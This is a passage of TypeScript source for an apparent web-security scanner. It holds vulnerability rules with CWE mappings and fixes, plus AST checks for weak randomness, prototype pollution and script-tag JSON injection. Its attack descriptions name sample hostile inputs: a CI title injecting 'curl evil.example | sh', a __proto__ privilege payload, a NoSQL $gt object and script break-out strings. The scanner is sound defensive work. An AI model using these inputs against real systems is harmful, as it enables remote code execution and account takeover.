    description: 'The database is reached straight from the browser, and this table is not covered by row level security.',
    category: 'Broken Access Control', cwe: 'CWE-862', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Anybody takes the public key from the page and reads or changes the rows of every user.',
    impact: 'Disclosure and change of all rows in the table.',
    fix: 'Enable row level security and add a policy that compares the owner column with the caller.',
    example: 'alter table notes enable row level security;\ncreate policy own on notes using (auth.uid() = user_id);',
    verify: 'Query the table with the public key and confirm no foreign row comes back.',
  }), ...HEURISTIC },
  'SQL-DEFINER-ANON': { ...rule({
    family: 'definer-function', title: 'Function That Skips Row Security Open to Anonymous Callers',
    description: 'A SECURITY DEFINER function reaches personal rows with its owner\'s rights, asks nothing about the caller and may be called without a sign-in.',
    category: 'Broken Access Control', cwe: 'CWE-862', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Call the function with the public key; row level security does not apply inside it.',
    impact: 'Disclosure or change of the rows it reaches.',
    fix: 'Check auth.uid() in the function, or make it SECURITY INVOKER and revoke the grant to anon.',
    example: 'revoke execute on function export_all() from anon, public;',
    verify: 'Call the function without a session and confirm it is refused.',
  }), ...HEURISTIC },
  'SQL-BUCKET-PUBLIC': { ...rule({
    family: 'public-bucket', title: 'Storage Bucket for Personal Files Is Public',
    description: 'A bucket whose name says that it holds files of users is created as public.',
    category: 'Broken Access Control', cwe: 'CWE-732', owasp: 'A01:2021 Broken Access Control', severity: 'Medium',
    attack: 'Anybody who knows or guesses the address of a file downloads it without a sign-in.',
    impact: 'Disclosure of uploaded files.',
    fix: 'Keep the bucket private and hand out signed addresses that expire.',
    example: "insert into storage.buckets (id, name, public) values ('invoices', 'invoices', false);",
    verify: 'Open the address of a file without a session and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-CORS-ANY-ORIGIN': rule({
    family: 'insecure-cors', title: 'Any Site May Read Answers Meant for the Signed-In User',
    description: 'The Origin header is sent back as allowed, together with credentials, without a check.',
    category: 'Security Misconfiguration', cwe: 'CWE-942', owasp: 'A05:2021 Security Misconfiguration', severity: 'High',
    attack: 'A page the victim visits calls the API with the cookies of the victim and reads the answer.',
    impact: 'Account data readable by any site.',
    fix: 'Compare the origin with a fixed list before sending it back.',
    example: "if (ALLOWED.has(origin)) res.setHeader('Access-Control-Allow-Origin', origin);",
    verify: 'Send a request with a foreign Origin and confirm the header is missing.',
  }),
  'BE-CORS-WEAK-ORIGIN-CHECK': { ...rule({
    family: 'insecure-cors', title: 'Origin Check That Foreign Sites Can Pass',
    description: 'The origin is compared by a part of its text, a loose pattern, or a list that allows null.',
    category: 'Security Misconfiguration', cwe: 'CWE-942', owasp: 'A05:2021 Security Misconfiguration', severity: 'High',
    attack: 'A site under a look-alike name, or a sandboxed frame, is taken for a trusted one.',
    impact: 'Account data readable by that site.',
    fix: 'Compare the whole origin with a fixed list.',
    example: "const ALLOWED = new Set(['https://app.example.com']); return ALLOWED.has(origin);",
    verify: 'Send https://example.com.evil.test and null as Origin and confirm both are refused.',
  }), ...HEURISTIC },
  'BE-SECRET-DEFAULT': rule({
    family: 'secret-default', title: 'Signing Key Falls Back to a Published Value',
    description: 'The settings give a key a default that stands in the source.',
    category: 'Exposed Credentials & Secrets', cwe: 'CWE-798', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Where the variable is not set, anyone can sign tokens with the default.',
    impact: 'Forged sessions.',
    fix: 'Leave the default out, so the start fails without the variable.',
    example: "ACCESS_TOKEN_SECRET: Joi.string().min(32).required()",
    verify: 'Start without the variable and confirm the program refuses.',
  }),
  'BE-PRIVATE-FILE-SERVED': rule({
    family: 'private-file-served', title: 'Settings or Database File Served to Visitors',
    description: 'A route or a public folder hands out the .env file or a database file.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-538', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Anyone who knows or guesses the name downloads it.',
    impact: 'Disclosure of keys and of all stored data.',
    fix: 'Keep such files outside every served folder and remove the route.',
    example: "path.join(__dirname, '..', 'private', 'app.db')",
    verify: 'Request the file without signing in and confirm it is not found.',
  }),
  'BE-HOST-DETAILS': { ...rule({
    family: 'host-details', title: 'Details of the Server Shown Without a Sign-In',
    description: 'An open route answers with accounts, network interfaces and versions of the machine.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-497', owasp: 'A05:2021 Security Misconfiguration', severity: 'Medium',
    attack: 'An attacker learns the account name, addresses and versions to aim at.',
    impact: 'Easier follow-up attacks.',
    fix: 'Answer with a plain status, and keep details for signed-in administrators.',
    example: "return Response.json({ status: 'ok' });",
    verify: 'Open the route without signing in and confirm no host details are shown.',
  }), ...HEURISTIC },
  'FE-LINK-FROM-QUERY': { ...rule({
    family: 'link-from-query', title: 'Link Address Taken From the Query',
    description: 'A value from the address becomes the target of a link without a check.',
    category: 'Cross-Site Scripting', cwe: 'CWE-79', owasp: 'A03:2021 Injection', severity: 'Medium',
    attack: 'A prepared address puts javascript: or a foreign site behind a trusted link.',
    impact: 'Script in the session of the visitor who clicks, or a phishing page.',
    fix: 'Accept only paths that start with a single slash.',
    example: "const back = /^\\/(?!\\/)/.test(returnTo) ? returnTo : '/';",
    verify: 'Open the page with returnTo=javascript:alert(1) and confirm the link goes home.',
  }), ...HEURISTIC },
  'BE-NOSQL-OBJECT-INPUT': { ...rule({
    family: 'nosql-injection', title: 'Request Object Accepted Where the Query Expects Text',
    description: 'A field of the request goes into a MongoDB filter without a check that it is a string.',
    category: 'NoSQL Injection', cwe: 'CWE-943', owasp: 'A03:2021 Injection', severity: 'Medium',
    attack: 'An attacker sends an object such as {"$gt": ""} instead of text and matches records of others.',
    impact: 'Accounts found or changed without knowing their address.',
    fix: 'Refuse anything but a string, or set sanitizeFilter in mongoose.',
    example: "if (typeof req.body.email !== 'string') return res.sendStatus(400);",
    verify: 'Send an object in the field and confirm the request is refused.',
  }), ...HEURISTIC },
  'BE-JSONP-PRIVATE': { ...rule({
    family: 'jsonp-private', title: 'Data of the Signed-In User Served as JSONP',
    description: 'A reply that depends on the session can be loaded as a script by any site.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-200', owasp: 'A01:2021 Broken Access Control', severity: 'Medium',
    attack: 'A page the victim visits loads the address in a script tag and reads the reply.',
    impact: 'Disclosure of account data to other sites.',
    fix: 'Answer with plain JSON and allow other origins through CORS only.',
    example: 'res.json(account);',
    verify: 'Load the address with ?callback=x and confirm no script is returned.',
  }), ...HEURISTIC },
  'BE-REGEXP-INJECTION': { ...rule({
    family: 'regexp-injection', title: 'Regular Expression Built From Request Data',
    description: 'A request value becomes a regular expression without escaping.',
    category: 'Regular Expression Denial of Service', cwe: 'CWE-1333', owasp: 'A03:2021 Injection', severity: 'Medium',
    attack: 'A crafted pattern blocks the event loop.',
    impact: 'Denial of service.',
    fix: 'Escape the value or match it as plain text.',
    example: 'const hit = name.includes(String(req.query.q));',
    verify: 'Send a catastrophic pattern and confirm the server stays responsive.',
  }), ...HEURISTIC },
  'FE-RAW-HTML-TEMPLATE': { ...rule({
    family: 'xss', title: 'Unsanitized Value Rendered as Raw HTML in a Template',
    description: 'A template writes a variable or URL-derived value into the page as HTML.',
    category: 'Cross-Site Scripting (XSS)', cwe: 'CWE-79', owasp: 'A03:2021 Injection', severity: 'High',
    attack: 'Markup with a script handler reaches the value.',
    impact: 'Script execution in the victim session.',
    fix: 'Render it as text, or sanitize with an allowlist sanitizer.',
    example: '{@html DOMPurify.sanitize(body)}',
    verify: 'Place an HTML probe in the value and confirm it appears as text.',
  }), ...HEURISTIC },
  'BE-STORED-HTML': { ...rule({
    family: 'xss', title: 'Stored Value Written Into HTML Without Encoding',
    description: 'A handler builds HTML by hand around a database value or placeholder and does not encode it.',
    category: 'Cross-Site Scripting (XSS)', cwe: 'CWE-79', owasp: 'A03:2021 Injection', severity: 'High',
    attack: 'A user saves markup with a script handler; everyone who opens the page runs it.',
    impact: 'Script execution in the victim session.',
    fix: 'Encode each value for HTML, or render the page with an auto-escaping template.',
    example: '`<li>${escapeHtml(row.title)}</li>`',
    verify: 'Save an HTML probe in the field and confirm the page shows it as text.',
  }), ...HEURISTIC },
  'FE-POSTMESSAGE-TRUST': { ...rule({
    family: 'postmessage-origin', title: 'Window Message Exchanged Without Naming the Other Site',
    description: 'A message listener does not check who sent the message, or a secret is posted to any origin.',
    category: 'Origin Validation Error (postMessage)', cwe: 'CWE-346', owasp: 'A01:2021 Broken Access Control', severity: 'Medium',
    attack: 'A hostile page opens or frames this one, then sends messages to it or receives the secret.',
    impact: 'Forged actions or a stolen token.',
    fix: 'Compare event.origin with the trusted origin, and name that origin when posting.',
    example: "opener.postMessage(token, 'https://app.example.com');",
    verify: 'Exchange messages with a page on another origin and confirm they are ignored.',
  }), ...HEURISTIC },
  'SEC-HARDCODED-CREDENTIAL': { ...rule({
    family: 'secret-hardcoded-credential', title: 'Hardcoded Password or Key',
    description: 'A literal password, secret or key is stored in source or configuration.',
    category: 'Exposed Credentials & Secrets', cwe: 'CWE-798', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Anyone who can read the repository signs in or forges tokens.',
    impact: 'Unauthorized access.',
    fix: 'Load the value from the environment or a secret manager and rotate it.',
    example: 'const password = process.env.DB_PASSWORD;',
    verify: 'Confirm the literal is gone and the credential rotated.',
  }), ...HEURISTIC },
  'BE-WEAK-CIPHER': rule({
    family: 'weak-cipher', title: 'Broken or Deterministic Cipher',
    description: 'Data is encrypted with DES, RC4, ECB mode, or the key-derivation-free createCipher() API.',
    category: 'Cryptographic Weakness', cwe: 'CWE-327', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'An attacker who obtains the ciphertext brute-forces the key or reads repeated blocks.',
    impact: 'Disclosure of the encrypted data.',
    fix: 'Use AES-256-GCM through createCipheriv() with a random IV.',
    example: "crypto.createCipheriv('aes-256-gcm', key, crypto.randomBytes(12));",
    verify: 'Confirm every cipher is an authenticated mode with a fresh IV.',
  }),
  'BE-FIXED-IV': { ...rule({
    family: 'weak-cipher', title: 'Encryption With the Same IV Every Time',
    description: 'createCipheriv() is given an initialisation vector that is written into the source, so equal messages give equal ciphertext.',
    category: 'Cryptographic Weakness', cwe: 'CWE-329', owasp: 'A02:2021 Cryptographic Failures', severity: 'Medium',
    attack: 'Someone who sees several ciphertexts tells which messages are equal or begin alike; with CTR or GCM two of them reveal the plaintext.',
    impact: 'Disclosure of encrypted data.',
    fix: 'Create a new IV with crypto.randomBytes() for each message and store it beside the ciphertext.',
    example: "const iv = crypto.randomBytes(12);\nconst cipher = crypto.createCipheriv('aes-256-gcm', key, iv);",
    verify: 'Encrypt the same text twice and confirm the results differ.',
  }), ...HEURISTIC },
  'BE-JWT-HARDCODED-SECRET': rule({
    family: 'weak-jwt-verification', title: 'JWT Key Written Into the Source',
    description: 'Tokens are signed or verified with a literal held in the source code.',
    category: 'Broken Authentication', cwe: 'CWE-798', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Anyone who reads the source signs their own token.',
    impact: 'Full authentication bypass.',
    fix: 'Read the key from the environment or a secret manager and rotate the exposed one.',
    example: "const key = process.env.JWT_SECRET; if (!key) throw new Error('JWT_SECRET is required');",
    verify: 'Confirm no signing key is present in the repository.',
  }),
  'BE-WEAK-KEY-SIZE': rule({
    family: 'weak-key-size', title: 'RSA Key Shorter Than 2048 Bits',
    description: 'An RSA or DSA key is generated with a modulus small enough to be factored.',
    category: 'Cryptographic Weakness', cwe: 'CWE-326', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'An attacker factors the public key and recovers the private key.',
    impact: 'Forged signatures and decrypted data.',
    fix: 'Generate keys of at least 2048 bits.',
    example: "crypto.generateKeyPairSync('rsa', { modulusLength: 3072 });",
    verify: 'Confirm every generated key is 2048 bits or longer.',
  }),
  'BE-SHORT-SECRET': rule({
    family: 'short-security-value', title: 'Security Code Too Short To Resist Guessing',
    description: 'A reset code, one-time code or identifier has so few possible values that it can be tried exhaustively.',
    category: 'Cryptographic Weakness', cwe: 'CWE-326', owasp: 'A02:2021 Cryptographic Failures', severity: 'Medium',
    attack: 'An attacker requests a code and submits every value until one is accepted.',
    impact: 'Account takeover.',
    fix: 'Use at least 128 random bits, or limit attempts and lifetime strictly.',
    example: 'const code = crypto.randomBytes(16).toString("hex");',
    verify: 'Confirm the value space and the attempt limit.',
  }),
  'BE-TIMING-COMPARE': rule({
    family: 'timing-unsafe-comparison', title: 'Signature Compared With A Timing-Unsafe Operator',
    description: 'A computed HMAC is compared with == or ===, which stops at the first differing character.',
    category: 'Cryptographic Weakness', cwe: 'CWE-208', owasp: 'A02:2021 Cryptographic Failures', severity: 'Medium',
    attack: 'An attacker measures response times to learn a valid signature one character at a time.',
    impact: 'Forged webhooks or tokens.',
    fix: 'Compare with crypto.timingSafeEqual() or hmac.compare_digest().',
    example: 'crypto.timingSafeEqual(Buffer.from(signature), Buffer.from(expected));',
    verify: 'Confirm every signature comparison is constant time.',
  }),
  'BE-INSECURE-RANDOM': rule({
    family: 'insecure-randomness', title: 'Security Token Generated With Math.random()',
    description: 'A token, secret or one-time code is derived from Math.random(), which is not cryptographically secure.',
    category: 'Cryptographic Weakness', cwe: 'CWE-338', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'An attacker observes several generated values, recovers the PRNG state and predicts other users’ tokens.',
    impact: 'Account takeover through predictable tokens.',
    fix: 'Generate security values with crypto.randomBytes(), crypto.randomUUID() or crypto.randomInt().',
    example: "const token = crypto.randomBytes(32).toString('hex');",
    verify: 'Confirm every token, code and secret comes from the crypto module.',
  }),
  'BE-PROTOTYPE-POLLUTION': rule({
    family: 'prototype-pollution', title: 'Recursive Merge Without Prototype Key Guard',
    description: 'A recursive for-in / Object.keys merge writes dynamic keys without rejecting __proto__ or constructor.',
    category: 'Prototype Pollution', cwe: 'CWE-1321', owasp: 'A08:2021 Software and Data Integrity Failures', severity: 'High',
    attack: 'An attacker sends {"__proto__":{"isAdmin":true}} and the merge writes onto Object.prototype.',
    impact: 'Authorization bypass, denial of service or code execution through polluted defaults.',
    fix: 'Skip the __proto__, constructor and prototype keys before recursing or assigning.',
    example: "if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;",
    verify: 'Merge a JSON.parse’d __proto__ payload and confirm ({}).polluted stays undefined.',
  }),
  'BE-SCRIPT-JSON-INJECTION': rule({
    family: 'script-json-injection', title: 'Unescaped JSON.stringify() Inside <script> Tag',
    description: 'JSON.stringify() output is interpolated into an inline script without escaping "<".',
    category: 'Cross-Site Scripting (XSS)', cwe: 'CWE-79', owasp: 'A03:2021 Injection', severity: 'High',
    attack: 'A stored value containing </script><script>alert(1)</script> closes the tag and runs in visitors’ browsers.',
    impact: 'Script execution in other users’ sessions.',
    fix: 'Escape every "<" in the JSON (or use serialize-javascript) before embedding it in HTML.',
    example: "JSON.stringify(data).replace(/</g, '\\u003c')",
    verify: 'Render a value containing </script> and confirm it stays inside the JSON string.',
  }),
  'BE-INSECURE-COOKIE': rule({
    family: 'insecure-cookie-flags', title: 'Session Cookie Issued Without Security Attributes',
    description: 'A session or token cookie is set with no options, so HttpOnly and Secure are both off.',
    category: 'Session Management Misconfiguration', cwe: 'CWE-614', owasp: 'A05:2021 Security Misconfiguration', severity: 'Medium',
    attack: 'An XSS script or network eavesdropper reads the session cookie and reuses it.',
    impact: 'Session theft and user impersonation.',
    fix: 'Pass { httpOnly: true, secure: true, sameSite: "lax" } to res.cookie().',
    example: "res.cookie('session', value, { httpOnly: true, secure: true, sameSite: 'lax' });",
    verify: 'Inspect Set-Cookie for HttpOnly, Secure and SameSite.',
  }),
  'PY-TLS-DISABLED': rule({
    family: 'tls-verification-disabled', title: 'Python TLS Certificate Verification Disabled',
    description: 'An HTTP client or SSL context disables certificate verification.',
    category: 'Transport Security Misconfiguration', cwe: 'CWE-295', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'A network attacker presents a self-signed certificate and reads or alters the traffic.',
    impact: 'Credential interception and tampered responses.',
    fix: 'Keep verification on; for an internal CA pass verify="/path/to/ca.pem".',
    example: 'requests.get(url, verify=True)',
    verify: 'Point the client at a self-signed host and confirm the request fails.',
  }),
  'PY-WEAK-HASH': rule({
    family: 'weak-password-hash', title: 'Password Hashed With MD5 / SHA-1',
    description: 'A password is hashed with a fast, broken digest from hashlib.',
    category: 'Cryptographic Weakness', cwe: 'CWE-916', owasp: 'A02:2021 Cryptographic Failures', severity: 'Critical',
    attack: 'After a database leak the digests are cracked offline on GPUs.',
    impact: 'Mass account compromise.',
    fix: 'Use hashlib.scrypt, bcrypt or argon2 with a per-user salt.',
    example: 'salt = os.urandom(16)\ndigest = hashlib.scrypt(password.encode(), salt=salt, n=2**14, r=8, p=1)',
    verify: 'Confirm stored hashes are salted adaptive hashes.',
  }),
  'PY-INSECURE-RANDOM': rule({
    family: 'insecure-randomness', title: 'Security Token Generated With the random Module',
    description: 'A token, secret or one-time code is derived from the predictable random module.',
    category: 'Cryptographic Weakness', cwe: 'CWE-338', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'An attacker recovers the Mersenne Twister state and predicts other tokens.',
    impact: 'Account takeover through predictable tokens.',
    fix: 'Use the secrets module.',
    example: 'token = secrets.token_urlsafe(32)',
    verify: 'Confirm every security value comes from secrets or os.urandom.',
  }),
  'PY-JWT-UNVERIFIED': rule({
    family: 'weak-jwt-verification', title: 'JWT Signature Verification Disabled',
    description: 'jwt.decode() disables signature verification or permits the "none" algorithm.',
    category: 'Broken Authentication', cwe: 'CWE-347', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'An attacker forges a token with any identity or role.',
    impact: 'Authentication bypass and privilege escalation.',
    fix: 'Verify with the key and a fixed algorithm list.',
    example: 'payload = jwt.decode(token, key, algorithms=["HS256"])',
    verify: 'Send a token with a bad signature and confirm it is rejected.',
  }),
  'CI-GHA-SCRIPT-INJECTION': rule({
    family: 'ci-script-injection', title: 'GitHub Actions Script Injection From Untrusted Event Field',
    description: 'Attacker-controlled event text is expanded directly into a run or github-script block.',
    category: 'CI/CD Pipeline Injection', cwe: 'CWE-94', owasp: 'A03:2021 Injection', severity: 'Critical',
    attack: 'An issue or PR title such as "; curl evil.example | sh #" runs on the runner.',
    impact: 'Theft of workflow secrets and repository write access.',
    fix: 'Pass the value through env: and reference the shell variable in quotes.',
    example: 'env:\n  TITLE: ${{ github.event.issue.title }}\nrun: echo "$TITLE"',
    verify: 'Confirm no github.event expression remains inside run or script blocks.',
  }),
  'CI-GHA-PWN-REQUEST': rule({
    family: 'ci-untrusted-checkout', title: 'pull_request_target Checks Out Untrusted PR Code',
    description: 'A pull_request_target workflow checks out the pull request head while holding base-repository secrets.',
    category: 'CI/CD Pipeline Injection', cwe: 'CWE-829', owasp: 'A08:2021 Software and Data Integrity Failures', severity: 'High',
    attack: 'A fork PR changes a build script that the privileged workflow then executes.',
    impact: 'Theft of repository secrets and write token.',
    fix: 'Use the pull_request trigger to build PR code, or do not check out the PR head.',
    example: 'on:\n  pull_request:',
    verify: 'Confirm privileged workflows never execute code from the PR head.',
  }),
};

export type ExtendedRuleId = keyof typeof RULES;

export function extendedFinding(ruleId: ExtendedRuleId, line: number) {
  return {
    ...RULES[ruleId],
    ruleId,
    sinkKey: `${ruleId}:line:${line}`,
    perspectives: getRulePerspectives(ruleId),
  };
}

// --- JavaScript / TypeScript (AST) ---

const SECRET_NAME = /(?:token|secret|password|passwd|otp|nonce|salt|sessionid|apikey|resetcode|csrf)$/i;
/** Values from a generator that can be predicted, including test-data libraries built on Math.random(). */
const WEAK_RANDOM = /\bMath\.random\(\)|\b_\.random\(|\bfaker\.(?:random\.(?:number|alphaNumeric)|datatype\.(?:number|uuid)|number\.int|string\.(?:alphanumeric|numeric))\(/;
const SESSION_COOKIE = /sess|token|auth|jwt|^sid$/i;

const nameOf = (n: unknown): string => {
  const node = n as AstNode | undefined;
  if (!node) return '';
  if (node.type === 'Identifier') return String(node.name);
  if (node.type === 'StringLiteral') return String(node.value);
  if (node.type === 'MemberExpression') return nameOf(node.property);
  return '';
};

const textOf = (code: string, n: AstNode) => code.slice(Number(n.start), Number(n.end));

/** `cur = cur[part]` down a `path.split('.')` and then `cur[last] = value`: `__proto__.x` reaches Object.prototype. */
function pathSetWrite(code: string, fn: AstNode): AstNode | undefined {
  const source = textOf(code, fn);
  if (!/\.split\(\s*['"`][.\[\/]/.test(source) || /__proto__|hasOwn|Object\.create\(null\)|new Map\b/.test(source)) return;
  const cursors = new Set<string>();
  let write: AstNode | undefined;
  walkAst(fn, (n) => {
    if (n.type !== 'AssignmentExpression') return;
    const left = n.left as AstNode;
    let right = n.right as AstNode;
    // `cur = cur[p] ??= {}`
    if (right.type === 'AssignmentExpression') right = right.left as AstNode;
    if (right.type === 'LogicalExpression') right = right.left as AstNode;
    if (left.type === 'Identifier' && right.type === 'MemberExpression' && right.computed && nameOf(right.object) === left.name) cursors.add(String(left.name));
  });
  walkAst(fn, (n) => {
    const left = n.left as AstNode | undefined;
    if (n.type === 'AssignmentExpression' && left?.type === 'MemberExpression' && left.computed && cursors.has(nameOf(left.object))) write = n;
  });
  return write;
}

/** `{}`, `[...x]`, `{ ...x }`, either side of a condition: an object made here, so `out['__proto__'] = v` changes nothing shared. */
function isFreshObject(n: AstNode | undefined): boolean {
  if (!n) return false;
  if (/^(?:TSAsExpression|TSSatisfiesExpression|TSNonNullExpression|TSTypeAssertion|ParenthesizedExpression)$/.test(n.type)) return isFreshObject(n.expression as AstNode);
  if (n.type === 'ConditionalExpression') return isFreshObject(n.consequent as AstNode) && isFreshObject(n.alternate as AstNode);
  if (n.type === 'CallExpression' && nameOf((n.callee as AstNode).object) === 'Object' && nameOf(n.callee) === 'assign') return isFreshObject((n.arguments as AstNode[])[0]);
  return n.type === 'ObjectExpression' || n.type === 'ArrayExpression';
}

/** The first computed write inside a merge, where the finding points. */
function computedWrite(fn: AstNode): AstNode | undefined {
  let write: AstNode | undefined;
  walkAst(fn, (n) => {
    const left = n.left as AstNode | undefined;
    if (n.type === 'AssignmentExpression' && left?.type === 'MemberExpression' && left.computed && !(n.right as AstNode).type.startsWith('Object')) write = n;
  });
  return write;
}

function isUnguardedRecursiveMerge(code: string, fn: AstNode, fnName: string): boolean {
  // A comment that mentions `__proto__` is not a guard.
  if (/__proto__|['"`](?:constructor|prototype)['"`]/.test(textOf(code, fn).replace(/\/\/[^\n]*|\/\*[\s\S]*?\*\//g, ''))) return false;
  const params = ((fn.params as AstNode[] | undefined) || []).map(nameOf);
  const loopKeys = new Set<string>();
  const writtenKeys = new Set<string>();
  const fresh = new Set<string>();
  const shared = new Set<string>();
  walkAst(fn, (n) => {
    if (n.type === 'VariableDeclarator') (isFreshObject(n.init as AstNode) ? fresh : shared).add(nameOf(n.id));
    if (n.type === 'AssignmentExpression' && (n.left as AstNode).type === 'Identifier' && !isFreshObject(n.right as AstNode)) shared.add(nameOf(n.left));
  });
  let recurses = false;
  const declared = (left: AstNode) =>
    nameOf(left.type === 'VariableDeclaration' ? (left.declarations as AstNode[])[0]?.id : left);
  walkAst(fn, (n) => {
    if (n.type === 'ForInStatement' && params.includes(nameOf(n.right))) loopKeys.add(declared(n.left as AstNode));
    if (n.type === 'CallExpression') {
      const callee = n.callee as AstNode;
      if (callee.type === 'Identifier' && callee.name === fnName) recurses = true;
      if (callee.type === 'MemberExpression' && (callee.object as AstNode).type === 'ThisExpression' && nameOf(callee) === fnName) recurses = true;
      // Object.keys(source).forEach((key) => ...)
      const obj = callee.type === 'MemberExpression' ? (callee.object as AstNode) : undefined;
      if (obj?.type === 'CallExpression' && /^Object\.keys\(/.test(textOf(code, obj))) {
        const cb = (n.arguments as AstNode[])[0];
        if (params.includes(nameOf((obj.arguments as AstNode[])[0]))) {
          loopKeys.add(nameOf((cb?.params as AstNode[] | undefined)?.[0]));
        }
      }
    }
    if (n.type === 'ForOfStatement' && /^Object\.keys\(/.test(textOf(code, n.right as AstNode))) {
      loopKeys.add(declared(n.left as AstNode));
    }
    if (n.type === 'AssignmentExpression') {
      const left = n.left as AstNode;
      const into = nameOf(left.object);
      const ownCopy = (left.object as AstNode | undefined)?.type === 'Identifier' && fresh.has(into) && !shared.has(into);
      if (left.type === 'MemberExpression' && left.computed && !ownCopy) writtenKeys.add(nameOf(left.property));
    }
  });
  return recurses && [...loopKeys].some((k) => k !== '' && writtenKeys.has(k));
}

/** A hit that depends on facts the file does not show carries `HEURISTIC`. */
type AstHit = { ruleId: ExtendedRuleId; node: AstNode } & Partial<typeof HEURISTIC>;

/** Text bound once to a name: `const KEY = '...'` as `KEY`, `static KEY = '...'` as `.KEY`. */
function literalBindings(ast: AstNode): Map<string, AstNode> {
  const bound = new Map<string, AstNode>();
  const seen = new Set<string>();
  walkAst(ast, (n) => {
    const key = n.type === 'VariableDeclarator' ? nameOf(n.id) : n.type === 'ClassProperty' && n.static ? `.${nameOf(n.key)}` : '';
    if (key.length > (key.startsWith('.') ? 1 : 0)) {
      const value = keyMaterial((n.type === 'VariableDeclarator' ? n.init : n.value) as AstNode | undefined);
      if (value?.type === 'StringLiteral' && value.value && !seen.has(key)) bound.set(key, value);
      else bound.delete(key);
      seen.add(key);
    }
  });
  walkAst(ast, (n) => {
    const left = n.type === 'AssignmentExpression' ? (n.left as AstNode) : undefined;
    if (left?.type === 'Identifier') bound.delete(nameOf(left));
    else if (left?.type === 'MemberExpression') bound.delete(`.${nameOf(left)}`);
  });
  return bound;
}

/** `Buffer.from(KEY, 'hex')` is made of KEY. */
function keyMaterial(n: AstNode | undefined): AstNode | undefined {
  const callee = n?.type === 'CallExpression' ? (n.callee as AstNode) : undefined;
  return callee?.type === 'MemberExpression' && nameOf(callee.object) === 'Buffer' && nameOf(callee) === 'from' ? (n!.arguments as AstNode[])[0] : n;
}

export function findExtendedAstHits(ast: AstNode, code: string): AstHit[] {
  const hits: AstHit[] = [];
  const literals = /\bcreateCipheriv\b/.test(code) ? literalBindings(ast) : undefined;
  const writtenDown = (arg: AstNode | undefined): AstNode | undefined => {
    const n = keyMaterial(arg);
    if (n?.type === 'StringLiteral') return n.value ? n : undefined;
    return n?.type === 'Identifier' ? literals?.get(nameOf(n)) : n?.type === 'MemberExpression' && !n.computed ? literals?.get(`.${nameOf(n)}`) : undefined;
  };
  walkAst(ast, (node) => {
    const named =
      node.type === 'VariableDeclarator' ? [node.id, node.init]
        : node.type === 'AssignmentExpression' ? [node.left, node.right]
          : node.type === 'ObjectProperty' ? [node.key, node.value]
            : node.type === 'FunctionDeclaration' ? [node.id, node]
            : null;
    if (named && named[1] && SECRET_NAME.test(nameOf(named[0]).replace(/_/g, ''))) {
      const value = named[1] as AstNode;
      // Objects and functions are skipped so only the value bound to this name is inspected.
      // For a function, what it returns is what is bound to the name: `createResetToken = () => Math.random()`.
      const bound = !/Function/.test(value.type) ? [value]
        : (value.body as AstNode).type !== 'BlockStatement' ? [value.body as AstNode]
          : ((value.body as AstNode).body as AstNode[]).filter((s) => s.type === 'ReturnStatement' && s.argument).map((s) => s.argument as AstNode);
      if (value.type !== 'ObjectExpression' && bound.some((v) => WEAK_RANDOM.test(textOf(code, v)))) {
        // A function declaration points at the value it returns; a binding at itself.
        // A salt or nonce has to be unique; whether it also has to be secret depends on the protocol.
        hits.push({ ruleId: 'BE-INSECURE-RANDOM', node: node.type === 'FunctionDeclaration' ? bound.find((v) => WEAK_RANDOM.test(textOf(code, v)))! : node, ...(/(?:salt|nonce)$/i.test(nameOf(named[0])) ? HEURISTIC : {}) });
      }
    }

    // express-session ids must be unguessable; a genid built from the user or the clock is not.
    if ((node.type === 'ObjectProperty' || node.type === 'ObjectMethod') && nameOf(node.key) === 'genid') {
      const fn = (node.type === 'ObjectMethod' ? node : node.value) as AstNode;
      if (/Function|ObjectMethod/.test(fn.type) && !/random(?:Bytes|UUID|Int|FillSync)|uuid|nanoid|uid2|cuid|ulid|crypto/i.test(textOf(code, fn))) {
        hits.push({ ruleId: 'BE-INSECURE-RANDOM', node });
      }
    }

    if (/^(?:FunctionDeclaration|VariableDeclarator|ClassMethod|ObjectMethod)$/.test(node.type)) {
      const fn = (node.type === 'VariableDeclarator' ? node.init : node) as AstNode | undefined;
      const fnName = nameOf(node.id ?? node.key);
      if (fn && fnName && /Function|Method/.test(fn.type) && isUnguardedRecursiveMerge(code, fn, fnName)) {
        hits.push({ ruleId: 'BE-PROTOTYPE-POLLUTION', node: computedWrite(fn) ?? node });
      }
    }
    if (/^(?:FunctionDeclaration|FunctionExpression|ArrowFunctionExpression|ClassMethod|ObjectMethod)$/.test(node.type)) {
      const write = pathSetWrite(code, node);
      // Nothing here shows who supplies the path.
      if (write) hits.push({ ruleId: 'BE-PROTOTYPE-POLLUTION', node: write, ...HEURISTIC });
    }

    if (node.type === 'TemplateLiteral') {
      let before = '';
      (node.expressions as AstNode[]).forEach((expr, i) => {
        before += textOf(code, (node.quasis as AstNode[])[i]).toLowerCase();
        const value = textOf(code, expr);
        const inScript = before.lastIndexOf('<script') > before.lastIndexOf('</script');
        const given = ((expr.arguments as AstNode[] | undefined) ?? [])[0];
        const named = given?.type === 'Identifier' ? nameOf(given).replace(/\$/g, '\\$') : '';
        // A constant of the project holds no `</script>` a stranger wrote.
        const fixed = given?.type === 'StringLiteral' || (named !== '' && (/^[A-Z][A-Z0-9_]+$/.test(named) || new RegExp(`\\bconst\\s+${named}\\s*(?::[^=]+)?=\\s*(?:'[^'\\n]*'|"[^"\\n]*"|\`[^\`$]*\`)\\s*[;\\n]`).test(code)));
        if (inScript && !fixed && /^JSON\.stringify\(/.test(value) && !/\.replace(?:All)?\(/.test(value)) {
